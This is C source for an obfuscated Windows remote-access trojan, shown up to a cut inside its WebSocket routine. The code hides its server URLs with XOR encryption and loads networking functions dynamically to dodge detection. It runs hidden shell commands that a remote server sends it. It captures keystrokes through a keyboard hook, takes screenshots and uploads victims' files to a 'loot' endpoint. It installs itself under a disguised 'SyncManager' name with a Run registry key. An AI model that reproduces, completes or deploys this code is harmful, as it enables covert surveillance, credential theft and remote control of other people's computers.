
// Super Obfuscated Windows C2 Agent
// Dynamic API Resolution (No static WinHTTP imports) + Anti-Sandbox + String Encryption
// Compile: x86_64-w64-mingw32-gcc -o super_obsf_agent.exe super_obsf_agent.c cJSON.c -lws2_32 -lgdi32 -lcrypt32 -ladvapi32 -lshlwapi -I.

#define _WIN32_WINNT 0x0602
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>
#include <ctype.h>
#include <winsock2.h>
#include <windows.h>
#include <shlobj.h>
#include "cJSON.h"

// --- WINHTTP CONSTANTS & TYPES (Manual Definition) ---
#define WINHTTP_ACCESS_TYPE_DEFAULT_PROXY 0
#define WINHTTP_NO_PROXY_NAME NULL
#define WINHTTP_NO_PROXY_BYPASS NULL
#define WINHTTP_FLAG_SECURE 0x00800000
#define WINHTTP_OPTION_SECURITY_FLAGS 31
#define SECURITY_FLAG_IGNORE_UNKNOWN_CA 0x00000100
#define SECURITY_FLAG_IGNORE_CERT_DATE_INVALID 0x00002000
#define SECURITY_FLAG_IGNORE_CERT_CN_INVALID 0x00001000
#define SECURITY_FLAG_IGNORE_CERT_WRONG_USAGE 0x00000200
#define WINHTTP_NO_ADDITIONAL_HEADERS NULL
#define WINHTTP_DEFAULT_ACCEPT_TYPES NULL
typedef LPVOID HINTERNET;
#define INTERNET_PORT WORD
#define WINHTTP_NO_REFERER NULL
#define WINHTTP_OPTION_UPGRADE_TO_WEB_SOCKET 114
#define WINHTTP_QUERY_STATUS_CODE 19
#define WINHTTP_QUERY_FLAG_NUMBER 0x20000000
#define WINHTTP_HEADER_NAME_BY_INDEX NULL
#define WINHTTP_NO_HEADER_INDEX 0

typedef enum {
    WINHTTP_WEB_SOCKET_BINARY_MESSAGE_BUFFER_TYPE = 0,
    WINHTTP_WEB_SOCKET_BINARY_FRAGMENT_BUFFER_TYPE = 1,
    WINHTTP_WEB_SOCKET_UTF8_MESSAGE_BUFFER_TYPE = 2,
    WINHTTP_WEB_SOCKET_UTF8_FRAGMENT_BUFFER_TYPE = 3,
    WINHTTP_WEB_SOCKET_CLOSE_BUFFER_TYPE = 4
} WINHTTP_WEB_SOCKET_BUFFER_TYPE;

#define WINHTTP_WEB_SOCKET_SUCCESS_CLOSE_STATUS 1000

// --- TYPEDEFS FOR DYNAMIC FUNCTIONS ---
typedef HINTERNET (WINAPI *pWinHttpOpen)(LPCWSTR, DWORD, LPCWSTR, LPCWSTR, DWORD);
typedef HINTERNET (WINAPI *pWinHttpConnect)(HINTERNET, LPCWSTR, INTERNET_PORT, DWORD);
typedef HINTERNET (WINAPI *pWinHttpOpenRequest)(HINTERNET, LPCWSTR, LPCWSTR, LPCWSTR, LPCWSTR, LPCWSTR*, DWORD);
typedef BOOL (WINAPI *pWinHttpSendRequest)(HINTERNET, LPCWSTR, DWORD, LPVOID, DWORD, DWORD, DWORD_PTR);
typedef BOOL (WINAPI *pWinHttpReceiveResponse)(HINTERNET, LPVOID);
typedef BOOL (WINAPI *pWinHttpQueryDataAvailable)(HINTERNET, LPDWORD);
typedef BOOL (WINAPI *pWinHttpReadData)(HINTERNET, LPVOID, DWORD, LPDWORD);
typedef BOOL (WINAPI *pWinHttpCloseHandle)(HINTERNET);
typedef BOOL (WINAPI *pWinHttpSetOption)(HINTERNET, DWORD, LPVOID, DWORD);
typedef BOOL (WINAPI *pWinHttpQueryHeaders)(HINTERNET, DWORD, LPCWSTR, LPVOID, LPDWORD, LPDWORD);
typedef HINTERNET (WINAPI *pWinHttpWebSocketCompleteUpgrade)(HINTERNET, DWORD_PTR);
typedef DWORD (WINAPI *pWinHttpWebSocketReceive)(HINTERNET, PVOID, DWORD, DWORD*, WINHTTP_WEB_SOCKET_BUFFER_TYPE*);
typedef DWORD (WINAPI *pWinHttpWebSocketClose)(HINTERNET, USHORT, PVOID, DWORD);

// --- GLOBAL FUNC POINTERS ---
pWinHttpOpen fnWinHttpOpen;
pWinHttpConnect fnWinHttpConnect;
pWinHttpOpenRequest fnWinHttpOpenRequest;
pWinHttpSendRequest fnWinHttpSendRequest;
pWinHttpReceiveResponse fnWinHttpReceiveResponse;
pWinHttpQueryDataAvailable fnWinHttpQueryDataAvailable;
pWinHttpReadData fnWinHttpReadData;
pWinHttpCloseHandle fnWinHttpCloseHandle;
pWinHttpSetOption fnWinHttpSetOption;
pWinHttpQueryHeaders fnWinHttpQueryHeaders;
pWinHttpWebSocketCompleteUpgrade fnWinHttpWebSocketCompleteUpgrade;
pWinHttpWebSocketReceive fnWinHttpWebSocketReceive;
pWinHttpWebSocketClose fnWinHttpWebSocketClose;

#define POLL_INTERVAL_MS 3000
#define KEYLOG_BUFFER_SIZE 8192

// --- OBFUSCATION CONFIG ---
unsigned char HTTP_URL_ENC[] = { 0xD1, 0xCD, 0xCD, 0xC9, 0xCA, 0x83, 0x96, 0x96, 0xDC, 0xD7, 0xDE, 0xD5, 0xD0, 0xCA, 0xD1, 0x94, 0xD4, 0xD6, 0xDB, 0xD0, 0xD5, 0xD0, 0xCD, 0xC0, 0x94, 0xCE, 0xDC, 0xDC, 0xD2, 0xCA, 0x94, 0xDA, 0xCB, 0xD8, 0xCE, 0xDF, 0xD6, 0xCB, 0xDD, 0x97, 0xCD, 0xCB, 0xC0, 0xDA, 0xD5, 0xD6, 0xCC, 0xDD, 0xDF, 0xD5, 0xD8, 0xCB, 0xDC, 0x97, 0xDA, 0xD6, 0xD4, 0x00 };
unsigned char WS_URL_ENC[] = { 0xCE, 0xCA, 0xCA, 0x83, 0x96, 0x96, 0xDC, 0xD7, 0xDE, 0xD5, 0xD0, 0xCA, 0xD1, 0x94, 0xD4, 0xD6, 0xDB, 0xD0, 0xD5, 0xD0, 0xCD, 0xC0, 0x94, 0xCE, 0xDC, 0xDC, 0xD2, 0xCA, 0x94, 0xDA, 0xCB, 0xD8, 0xCE, 0xDF, 0xD6, 0xCB, 0xDD, 0x97, 0xCD, 0xCB, 0xC0, 0xDA, 0xD5, 0xD6, 0xCC, 0xDD, 0xDF, 0xD5, 0xD8, 0xCB, 0xDC, 0x97, 0xDA, 0xD6, 0xD4, 0x00 };
unsigned char KEY = 0xB9;

char C2_HTTP_URL[256];
char C2_WS_URL[256];

// GLOBALS
HINTERNET hSession = NULL;
char AGENT_ID[64] = {0};
char HOSTNAME[256] = {0};
char USERNAME[256] = {0};
volatile int keylog_active = 0;
HHOOK keyboard_hook = NULL;
char keylog_buffer[KEYLOG_BUFFER_SIZE];
size_t keylog_pos = 0;
volatile int realtime_mode = 0;
HINTERNET hWebSocket = NULL;
volatile HANDLE hChildProc = NULL;
volatile BOOL is_task_running = 0;

void DownloadFile(const char *remote_path);
void TakeScreenshot();
void SendResult(const char *id, const char *output, const char *status);
void ProcessTask(const char *raw_cmd, const char *id);

// --- UTILS ---
typedef struct { char host[256]; int port; char path[256]; int is_ssl; } URL_PARTS;

void ParseURL(const char *url, URL_PARTS *parts) {
    char *p = (char*)url;
    parts->is_ssl = 0; parts->port = 80;
    if (strstr(p, "https://") == p) { parts->is_ssl = 1; parts->port = 443; p += 8; } 
    else if (strstr(p, "http://") == p) { p += 7; } 
    else if (strstr(p, "wss://") == p) { parts->is_ssl = 1; parts->port = 443; p += 6; } 
    else if (strstr(p, "ws://") == p) { p += 5; }
    char *slash = strchr(p, '/');
    if (slash) {
        size_t len = slash - p; if (len > 255) len = 255;
        strncpy(parts->host, p, len); parts->host[len] = '\0'; strcpy(parts->path, slash);
    } else { strcpy(parts->host, p); strcpy(parts->path, "/"); }
}

static const char base64_chars[] = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
char* base64_encode(const unsigned char *data, size_t input_length) {
    size_t output_length = 4 * ((input_length + 2) / 3);
    char *encoded = (char*)malloc(output_length + 1);
    for (size_t i = 0, j = 0; i < input_length;) {
        uint32_t octet_a = i < input_length ? data[i++] : 0;
        uint32_t octet_b = i < input_length ? data[i++] : 0;
        uint32_t octet_c = i < input_length ? data[i++] : 0;
        uint32_t triple = (octet_a << 16) + (octet_b << 8) + octet_c;
        encoded[j++] = base64_chars[(triple >> 18) & 0x3F];
        encoded[j++] = base64_chars[(triple >> 12) & 0x3F];
        encoded[j++] = base64_chars[(triple >> 6) & 0x3F];
        encoded[j++] = base64_chars[triple & 0x3F];
    }
    int mod = input_length % 3;
    if (mod == 1) { encoded[output_length - 2] = '='; encoded[output_length - 1] = '='; }
    else if (mod == 2) { encoded[output_length - 1] = '='; }
    encoded[output_length] = '\0';
    return encoded;
}

void xor_decrypt(char *dst, const unsigned char *src, unsigned char key) {
    int i = 0; while(src[i] != 0x00 && i < 255) { dst[i] = src[i] ^ key; i++; }
    dst[i] = '\0';
}

// --- DYNAMIC LOADER ---
int InitDynamicImports() {
    HMODULE hLib = LoadLibrary("winhttp.dll"); 
    if (!hLib) return 0;
    fnWinHttpOpen = (pWinHttpOpen)GetProcAddress(hLib, "WinHttpOpen");
    fnWinHttpConnect = (pWinHttpConnect)GetProcAddress(hLib, "WinHttpConnect");
    fnWinHttpOpenRequest = (pWinHttpOpenRequest)GetProcAddress(hLib, "WinHttpOpenRequest");
    fnWinHttpSendRequest = (pWinHttpSendRequest)GetProcAddress(hLib, "WinHttpSendRequest");
    fnWinHttpReceiveResponse = (pWinHttpReceiveResponse)GetProcAddress(hLib, "WinHttpReceiveResponse");
    fnWinHttpQueryDataAvailable = (pWinHttpQueryDataAvailable)GetProcAddress(hLib, "WinHttpQueryDataAvailable");
    fnWinHttpReadData = (pWinHttpReadData)GetProcAddress(hLib, "WinHttpReadData");
    fnWinHttpCloseHandle = (pWinHttpCloseHandle)GetProcAddress(hLib, "WinHttpCloseHandle");
    fnWinHttpSetOption = (pWinHttpSetOption)GetProcAddress(hLib, "WinHttpSetOption");
    fnWinHttpQueryHeaders = (pWinHttpQueryHeaders)GetProcAddress(hLib, "WinHttpQueryHeaders");
    fnWinHttpWebSocketCompleteUpgrade = (pWinHttpWebSocketCompleteUpgrade)GetProcAddress(hLib, "WinHttpWebSocketCompleteUpgrade");
    fnWinHttpWebSocketReceive = (pWinHttpWebSocketReceive)GetProcAddress(hLib, "WinHttpWebSocketReceive");
    fnWinHttpWebSocketClose = (pWinHttpWebSocketClose)GetProcAddress(hLib, "WinHttpWebSocketClose");
    return (fnWinHttpOpen && fnWinHttpWebSocketReceive);
}

// --- HTTP REQUEST (DYNAMIC) ---
char* HTTP_Request(const char *url_str, const char *method, const char *data) {
    URL_PARTS p; ParseURL(url_str, &p);
    if (!hSession) return NULL;
    WCHAR wHost[256]; MultiByteToWideChar(CP_ACP, 0, p.host, -1, wHost, 256);
    HINTERNET hConnect = fnWinHttpConnect(hSession, wHost, p.port, 0);
    if(!hConnect) return NULL;
    WCHAR wPath[256]; MultiByteToWideChar(CP_ACP, 0, p.path, -1, wPath, 256);
    WCHAR wMethod[16]; MultiByteToWideChar(CP_ACP, 0, method, -1, wMethod, 16);
    DWORD flags = p.is_ssl ? WINHTTP_FLAG_SECURE : 0;
    HINTERNET hRequest = fnWinHttpOpenRequest(hConnect, wMethod, wPath, NULL, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, flags);
    if(!hRequest) { fnWinHttpCloseHandle(hConnect); return NULL; }
    if(p.is_ssl) {
        DWORD dwFlags = SECURITY_FLAG_IGNORE_UNKNOWN_CA | SECURITY_FLAG_IGNORE_CERT_DATE_INVALID | SECURITY_FLAG_IGNORE_CERT_CN_INVALID | SECURITY_FLAG_IGNORE_CERT_WRONG_USAGE;
        fnWinHttpSetOption(hRequest, WINHTTP_OPTION_SECURITY_FLAGS, &dwFlags, sizeof(dwFlags));
    }
    LPCWSTR headers = L"Content-Type: application/json\r\n";
    BOOL bResults = fnWinHttpSendRequest(hRequest, headers, -1L, (LPVOID)data, data ? strlen(data) : 0, data ? strlen(data) : 0, 0);
    if(bResults) bResults = fnWinHttpReceiveResponse(hRequest, NULL);
    char *response = NULL;
    if(bResults) {
        DWORD dwSize = 0; fnWinHttpQueryDataAvailable(hRequest, &dwSize);
        if(dwSize > 0) {
            response = (char*)malloc(dwSize + 1);
            DWORD dwDownloaded = 0;
            fnWinHttpReadData(hRequest, (LPVOID)response, dwSize, &dwDownloaded);
            response[dwDownloaded] = '\0';
        }
    }
    fnWinHttpCloseHandle(hRequest); fnWinHttpCloseHandle(hConnect);
    return response;
}

// --- ASYNC COMMAND EXECUTION & CANCELLATION ---
typedef struct { char cmd[4096]; char id[64]; } CmdParams;
DWORD WINAPI CommandThread(LPVOID param) {
    CmdParams *p = (CmdParams*)param;
    char *output = (char*)malloc(65536); output[0] = '\0';
    is_task_running = 1;

    SECURITY_ATTRIBUTES sa; sa.nLength = sizeof(SECURITY_ATTRIBUTES); sa.bInheritHandle = TRUE; sa.lpSecurityDescriptor = NULL;
    HANDLE hRead, hWrite;
    if (!CreatePipe(&hRead, &hWrite, &sa, 0)) { SendResult(p->id, "[!] Failed to create pipe", "Error"); free(output); free(p); is_task_running = 0; return 0; }
    SetHandleInformation(hRead, HANDLE_FLAG_INHERIT, 0);

    STARTUPINFO si; PROCESS_INFORMATION pi;
    ZeroMemory(&si, sizeof(si)); si.cb = sizeof(si); si.hStdError = hWrite; si.hStdOutput = hWrite;
    si.dwFlags |= STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW; si.wShowWindow = SW_HIDE;
    ZeroMemory(&pi, sizeof(pi));

    char full_cmd[4096]; snprintf(full_cmd, sizeof(full_cmd), "cmd.exe /c %s", p->cmd);
    if (!CreateProcess(NULL, full_cmd, NULL, NULL, TRUE, 0, NULL, NULL, &si, &pi)) { SendResult(p->id, "[!] Failed to start process", "Error"); CloseHandle(hRead); CloseHandle(hWrite); free(output); free(p); is_task_running = 0; return 0; }

    hChildProc = pi.hProcess;
    CloseHandle(hWrite);
    WaitForSingleObject(pi.hProcess, INFINITE);

    DWORD read; char buffer[4096]; DWORD totalRead = 0;
    while(ReadFile(hRead, buffer, sizeof(buffer)-1, &read, NULL) && read > 0) {
        if (totalRead + read < 65535) { buffer[read] = '\0'; strcat(output, buffer); totalRead += read; }
        else { strcat(output, "\n[Trunctated]"); break; }
    }
    if (strlen(output) == 0) strcpy(output, "[OK]");

    hChildProc = NULL;
    CloseHandle(pi.hProcess); CloseHandle(pi.hThread); CloseHandle(hRead);
    SendResult(p->id, output, "Completed");
    free(output); free(p); is_task_running = 0; return 0;
}

// --- KEYLOGGER (Buffered) ---
void SendKeylog(char *content) {
    if(!content || strlen(content) == 0) return;
    cJSON *root = cJSON_CreateObject();
    cJSON_AddStringToObject(root, "agent_id", AGENT_ID);
    cJSON_AddStringToObject(root, "window_title", "Windows Keylog");
    cJSON_AddStringToObject(root, "content", content);
    char *json = cJSON_PrintUnformatted(root);
    char url[512]; snprintf(url, sizeof(url), "%s/keystrokes/", C2_HTTP_URL);
    char *resp = HTTP_Request(url, "POST", json);
    if(resp) free(resp); free(json); cJSON_Delete(root);
}
void FlushKeylog() {
    if (keylog_pos == 0) return;
    keylog_buffer[keylog_pos] = '\0';
    SendKeylog(keylog_buffer);
    keylog_pos = 0;
    memset(keylog_buffer, 0, KEYLOG_BUFFER_SIZE);
}
LRESULT CALLBACK KeyboardProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode >= 0 && wParam == WM_KEYDOWN) {
        KBDLLHOOKSTRUCT *kb = (KBDLLHOOKSTRUCT*)lParam;
        BYTE keyState[256]; GetKeyboardState(keyState);
        WORD ch;
        if (ToAscii(kb->vkCode, kb->scanCode, keyState, &ch, 0) == 1) {
            if (keylog_pos < KEYLOG_BUFFER_SIZE - 1) keylog_buffer[keylog_pos++] = (char)ch;
        } else {
             const char *special = NULL;
            switch(kb->vkCode) { case VK_RETURN: special = "[ENT]"; break; case VK_BACK: special = "[BS]"; break; }
            if (special && (keylog_pos + strlen(special) < KEYLOG_BUFFER_SIZE)) {
                strcpy(keylog_buffer + keylog_pos, special); keylog_pos += strlen(special);
            }
        }
        if (keylog_pos >= 512) FlushKeylog();
    }
    return CallNextHookEx(keyboard_hook, nCode, wParam, lParam);
}
DWORD WINAPI KeyloggerThread(LPVOID param) {
    keyboard_hook = SetWindowsHookEx(WH_KEYBOARD_LL, KeyboardProc, NULL, 0); // No Debug Print
    MSG msg; while (keylog_active && GetMessage(&msg, NULL, 0, 0)) { TranslateMessage(&msg); DispatchMessage(&msg); }
    UnhookWindowsHookEx(keyboard_hook); FlushKeylog(); return 0;
}
void StartKeylogger() { if(!keylog_active) { keylog_active=1; CreateThread(NULL,0,KeyloggerThread,NULL,0,NULL); } }
void StopKeylogger() { keylog_active=0; PostQuitMessage(0); }

void SendResult(const char *id, const char *output, const char *status) {
    cJSON *root = cJSON_CreateObject();
    cJSON_AddStringToObject(root, "output", output); cJSON_AddStringToObject(root, "status", status);
    char *json = cJSON_PrintUnformatted(root);
    char url[512]; snprintf(url, sizeof(url), "%s/operations/result/%s", C2_HTTP_URL, id);
    char *resp = HTTP_Request(url, "POST", json);
    if(resp) free(resp); free(json); cJSON_Delete(root);
}

// --- PERSISTENCE (Direct API + Subdirectory) ---
void InstallPersistence(const char *id) {
    char exePath[MAX_PATH];
    if (!GetModuleFileName(NULL, exePath, MAX_PATH)) { SendResult(id, "Failed to get Module Path", "Error"); return; }

    char appData[MAX_PATH];
    if (FAILED(SHGetFolderPath(NULL, CSIDL_APPDATA, NULL, 0, appData))) { SendResult(id, "Failed to get AppData", "Error"); return; }

    // Create Subdirectory: %APPDATA%\SyncManager
    char dirPath[MAX_PATH];
    snprintf(dirPath, sizeof(dirPath), "%s\\SyncManager", appData);
    CreateDirectory(dirPath, NULL); // Ignore error if exists

    char destPath[MAX_PATH];
    snprintf(destPath, sizeof(destPath), "%s\\SyncHost.exe", dirPath);

    // 1. Copy File
    if (!CopyFile(exePath, destPath, FALSE)) {
        char err[128]; snprintf(err, sizeof(err), "Copy Failed: %lu", GetLastError());
        SendResult(id, err, "Error");
        return;
    }

    // 2. Add to Registry
    HKEY hKey;
    char regKey[] = "Software\\Microsoft\\Windows\\CurrentVersion\\Run"; 
    
    if (RegOpenKeyEx(HKEY_CURRENT_USER, regKey, 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        if (RegSetValueEx(hKey, "SyncManager", 0, REG_SZ, (const BYTE*)destPath, strlen(destPath) + 1) == ERROR_SUCCESS) {
            SendResult(id, "Persistence Installed: %APPDATA%\\SyncManager\\SyncHost.exe", "Completed");
        } else {
            SendResult(id, "Registry Write Failed", "Error");
        }
        RegCloseKey(hKey);
    } else {
        SendResult(id, "Failed to Access Startup Registry", "Error");
    }
}

void TrimWhitespace(char *str) {
    while(isspace((unsigned char)*str)) memmove(str, str + 1, strlen(str)); if(*str==0) return;
    char *end = str + strlen(str) - 1; while(end > str && isspace((unsigned char)*end)) end--; end[1] = '\0';
}

void ProcessTask(const char *raw_cmd, const char *id) {
    char cmd[4096]; strncpy(cmd, raw_cmd, sizeof(cmd)-1); cmd[sizeof(cmd)-1] = '\0';
    TrimWhitespace(cmd);
    if (_stricmp(cmd, "ls") == 0) strcpy(cmd, "dir");
    if (_stricmp(cmd, "persist") == 0) { InstallPersistence(id); return; }
    
    if (_stricmp(cmd, "powershell") == 0 || _stricmp(cmd, "powershell.exe") == 0 ||
        _stricmp(cmd, "cmd") == 0 || _stricmp(cmd, "cmd.exe") == 0) {
        SendResult(id, "[!] Error: Interactive shells are not supported.\n[+] Use: powershell -c \"Get-Process\"", "Error"); return;
    }
    if (_stricmp(cmd, "KEYLOG_ON") == 0) { StartKeylogger(); SendResult(id, "Started", "Completed"); return; }
    if (_stricmp(cmd, "KEYLOG_OFF") == 0) { StopKeylogger(); SendResult(id, "Stopped", "Completed"); return; }
    if (_stricmp(cmd, "REALTIME_ON") == 0) { realtime_mode = 1; SendResult(id, "WebSocket Enabled", "Completed"); return; }
    if (_stricmp(cmd, "REALTIME_OFF") == 0) { realtime_mode = 0; SendResult(id, "WebSocket Disabled", "Completed"); return; }
    
    if (strncmp(cmd, "download ", 9) == 0) { DownloadFile(cmd + 9); SendResult(id, "File download initiated", "Completed"); return; }
    
    if (strncmp(cmd, "cd ", 3) == 0) {
        char *path = cmd + 3;
        if (SetCurrentDirectory(path)) {
            char cwd[MAX_PATH]; GetCurrentDirectory(MAX_PATH, cwd);
            char msg[MAX_PATH + 32]; snprintf(msg, sizeof(msg), "Changed directory to: %s", cwd);
            SendResult(id, msg, "Completed");
        } else { SendResult(id, "[!] Failed to change directory", "Error"); }
        return;
    }
    if (strncmp(cmd, "pwd", 3) == 0) {
        char cwd[MAX_PATH]; if(GetCurrentDirectory(MAX_PATH, cwd)) SendResult(id, cwd, "Completed");
        else SendResult(id, "[!] Failed to get CWD", "Error");
        return;
    }
    if (_stricmp(cmd, "screenshot") == 0) { TakeScreenshot(); SendResult(id, "Screenshot captured", "Completed"); return; }
    if (strncmp(cmd, "spawn ", 6) == 0) {
        char *prog = cmd + 6; STARTUPINFO si; PROCESS_INFORMATION pi;
        ZeroMemory(&si, sizeof(si)); si.cb = sizeof(si); ZeroMemory(&pi, sizeof(pi));
        if (CreateProcess(NULL, prog, NULL, NULL, FALSE, CREATE_NEW_CONSOLE, NULL, NULL, &si, &pi)) {
            char msg[512]; snprintf(msg, sizeof(msg), "Spawned process: %lu", pi.dwProcessId);
            SendResult(id, msg, "Completed"); CloseHandle(pi.hProcess); CloseHandle(pi.hThread);
        } else {
            char msg[512]; snprintf(msg, sizeof(msg), "Failed to spawn. Error: %lu", GetLastError());
            SendResult(id, msg, "Error");
        }
        return;
    }
    if (_stricmp(cmd, "cancel") == 0) {
        if (hChildProc != NULL) { TerminateProcess(hChildProc, 1); SendResult(id, "Marked as completed (Process Killed)", "Completed"); }
        else { SendResult(id, "No active command running to cancel.", "Error"); }
        return;
    }
    if (is_task_running) { SendResult(id, "[!] Agent Busy. A command is already running.\nType 'cancel' to stop it.", "Error"); return; }
    
    CmdParams *params = (CmdParams*)malloc(sizeof(CmdParams)); strcpy(params->id, id); strcpy(params->cmd, cmd);
    CreateThread(NULL, 0, CommandThread, params, 0, NULL);
}

void PollHTTP() {
    char url[512]; snprintf(url, sizeof(url), "%s/operations/agent/%s/pending", C2_HTTP_URL, AGENT_ID);
    char *resp = HTTP_Request(url, "GET", NULL);
    if (resp) {
        cJSON *json = cJSON_Parse(resp);
        if (json && cJSON_IsArray(json)) {
            cJSON *item;
            cJSON_ArrayForEach(item, json) {
                cJSON *cmd = cJSON_GetObjectItem(item, "cmd"); cJSON *id = cJSON_GetObjectItem(item, "id");
                if(cmd && id) ProcessTask(cmd->valuestring, id->valuestring);
            }
        }
        cJSON_Delete(json); free(resp);
    }
}

// --- SCREENSHOT (Dynamic BMP) ---
void TakeScreenshot() {
    int width = GetSystemMetrics(SM_CXSCREEN); int height = GetSystemMetrics(SM_CYSCREEN);
    HDC hScreen = GetDC(NULL); HDC hDC = CreateCompatibleDC(hScreen);
    HBITMAP hBitmap = CreateCompatibleBitmap(hScreen, width, height);
    SelectObject(hDC, hBitmap); BitBlt(hDC, 0, 0, width, height, hScreen, 0, 0, SRCCOPY);
    
    BITMAP bmpScreen; GetObject(hBitmap, sizeof(BITMAP), &bmpScreen);
    BITMAPFILEHEADER bmfHeader; BITMAPINFOHEADER bi;
    bi.biSize = sizeof(BITMAPINFOHEADER); bi.biWidth = bmpScreen.bmWidth; bi.biHeight = bmpScreen.bmHeight;
    bi.biPlanes = 1; bi.biBitCount = 32; bi.biCompression = BI_RGB; bi.biSizeImage = 0; bi.biXPelsPerMeter = 0;
    bi.biYPelsPerMeter = 0; bi.biClrUsed = 0; bi.biClrImportant = 0;
    
    DWORD dwBmpSize = ((bmpScreen.bmWidth * bi.biBitCount + 31) / 32) * 4 * bmpScreen.bmHeight;
    HANDLE hDIB = GlobalAlloc(GHND, dwBmpSize); char *lpbitmap = (char *)GlobalLock(hDIB);
    GetDIBits(hScreen, hBitmap, 0, (UINT)bmpScreen.bmHeight, lpbitmap, (BITMAPINFO *)&bi, DIB_RGB_COLORS);
    
    DWORD totalSize = sizeof(BITMAPFILEHEADER) + sizeof(BITMAPINFOHEADER) + dwBmpSize;
    unsigned char *bmpBuffer = (unsigned char*)malloc(totalSize);
    bmfHeader.bfOffBits = (DWORD)sizeof(BITMAPFILEHEADER) + (DWORD)sizeof(BITMAPINFOHEADER);
    bmfHeader.bfSize = totalSize; bmfHeader.bfType = 0x4D42; bmfHeader.bfReserved1 = 0; bmfHeader.bfReserved2 = 0;
    
    memcpy(bmpBuffer, &bmfHeader, sizeof(BITMAPFILEHEADER));
    memcpy(bmpBuffer + sizeof(BITMAPFILEHEADER), &bi, sizeof(BITMAPINFOHEADER));
    memcpy(bmpBuffer + sizeof(BITMAPFILEHEADER) + sizeof(BITMAPINFOHEADER), lpbitmap, dwBmpSize);
    
    GlobalUnlock(hDIB); GlobalFree(hDIB); DeleteObject(hBitmap); DeleteDC(hDC); ReleaseDC(NULL, hScreen);
    char *b64 = base64_encode(bmpBuffer, totalSize); free(bmpBuffer);
    if(!b64) return;
    
    char filename[64]; snprintf(filename, sizeof(filename), "screenshot_%d.bmp", GetTickCount());
    cJSON *root = cJSON_CreateObject(); cJSON_AddStringToObject(root, "agent_id", AGENT_ID);
    cJSON_AddStringToObject(root, "filename", filename); cJSON_AddStringToObject(root, "data", b64);
    cJSON_AddStringToObject(root, "file_type", "image/bmp");
    char *json = cJSON_PrintUnformatted(root); cJSON_Delete(root); free(b64);
    
    char url[512]; snprintf(url, sizeof(url), "%s/loot/upload", C2_HTTP_URL);
    char *resp = HTTP_Request(url, "POST", json);
    if(resp) free(resp); free(json);
    SendResult("screenshot", "Screenshot uploaded to Loot", "Completed");
}

void DownloadFile(const char *remote_path) {
    FILE *fp = fopen(remote_path, "rb");
    if (!fp) { SendResult("file_transfer", "[!] Cannot open file", "Error"); return; }
    fseek(fp, 0, SEEK_END); long fsize = ftell(fp); fseek(fp, 0, SEEK_SET);
    unsigned char *data = (unsigned char*)malloc(fsize); if (!data) { fclose(fp); return; }
    fread(data, 1, fsize, fp); fclose(fp);
    char *b64 = base64_encode(data, fsize); free(data); if (!b64) return;
    const char *filename = strrchr(remote_path, '\\'); filename = filename ? filename + 1 : remote_path;
    cJSON *root = cJSON_CreateObject(); cJSON_AddStringToObject(root, "agent_id", AGENT_ID);
    cJSON_AddStringToObject(root, "filename", filename); cJSON_AddStringToObject(root, "data", b64);
    cJSON_AddStringToObject(root, "file_type", "application/octet-stream");
    char *json = cJSON_PrintUnformatted(root); cJSON_Delete(root); free(b64);
    char url[512]; snprintf(url, sizeof(url), "%s/loot/upload", C2_HTTP_URL);
    char *resp = HTTP_Request(url, "POST", json); if(resp) free(resp); free(json);
    char msg[512]; snprintf(msg, sizeof(msg), "File uploaded: %s (%ld bytes)", filename, fsize);
    SendResult("file_transfer", msg, "Completed");
}

void RunWebSocket() {
    URL_PARTS p; ParseURL(C2_WS_URL, &p);
    WCHAR wHost[256]; MultiByteToWideChar(CP_ACP, 0, p.host, -1, wHost, 256);
    
    HINTERNET hConnect = fnWinHttpConnect(hSession, wHost, p.port, 0);
    if (!hConnect) return;
    
    char full_path[512];
    if (strcmp(p.path, "/") == 0) snprintf(full_path, sizeof(full_path), "/agents/ws/%s", AGENT_ID);
    else snprintf(full_path, sizeof(full_path), "%s/agents/ws/%s", p.path, AGENT_ID);
    WCHAR wPath[256]; MultiByteToWideChar(CP_ACP, 0, full_path, -1, wPath, 256);
    
    DWORD req_flags = p.is_ssl ? WINHTTP_FLAG_SECURE : 0;
    HINTERNET hRequest = fnWinHttpOpenRequest(hConnect, L"GET", wPath, NULL, NULL, NULL, req_flags);
    if (!hRequest) { fnWinHttpCloseHandle(hConnect); return; }

    fnWinHttpSetOption(hRequest, WINHTTP_OPTION_UPGRADE_TO_WEB_SOCKET, NULL, 0);
    if (p.is_ssl) {
        DWORD dwFlags = SECURITY_FLAG_IGNORE_UNKNOWN_CA | SECURITY_FLAG_IGNORE_CERT_DATE_INVALID | SECURITY_FLAG_IGNORE_CERT_CN_INVALID | SECURITY_FLAG_IGNORE_CERT_WRONG_USAGE;
        fnWinHttpSetOption(hRequest, WINHTTP_OPTION_SECURITY_FLAGS, &dwFlags, sizeof(dwFlags));
    }
    
    fnWinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0, NULL, 0, 0, 0);
    fnWinHttpReceiveResponse(hRequest, NULL);
    
    DWORD dwStatusCode = 0; DWORD dwSize = sizeof(dwStatusCode);
    fnWinHttpQueryHeaders(hRequest, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER, WINHTTP_HEADER_NAME_BY_INDEX, &dwStatusCode, &dwSize, WINHTTP_NO_HEADER_INDEX);
    
    if (dwStatusCode != 101) {
         // Debug print removed for Stealth
    }
    
    hWebSocket = fnWinHttpWebSocketCompleteUpgrade(hRequest, 0);
    fnWinHttpCloseHandle(hRequest); fnWinHttpCloseHandle(hConnect);
    
    if(hWebSocket) {
        BYTE buf[4096]; DWORD len; WINHTTP_WEB_SOCKET_BUFFER_TYPE type;
        while(realtime_mode) {
            DWORD dwError = fnWinHttpWebSocketReceive(hWebSocket, buf, sizeof(buf), &len, &type);
            if(dwError != ERROR_SUCCESS) break;
            if(type == WINHTTP_WEB_SOCKET_CLOSE_BUFFER_TYPE) break;
            buf[len] = 0;
            cJSON *json = cJSON_Parse((char*)buf);
             if (json) {
                cJSON *cmd = cJSON_GetObjectItem(json, "cmd"); cJSON *id = cJSON_GetObjectItem(json, "id");
                if (cmd && id) ProcessTask(cmd->valuestring, id->valuestring);
                cJSON_Delete(json);
            }
        }
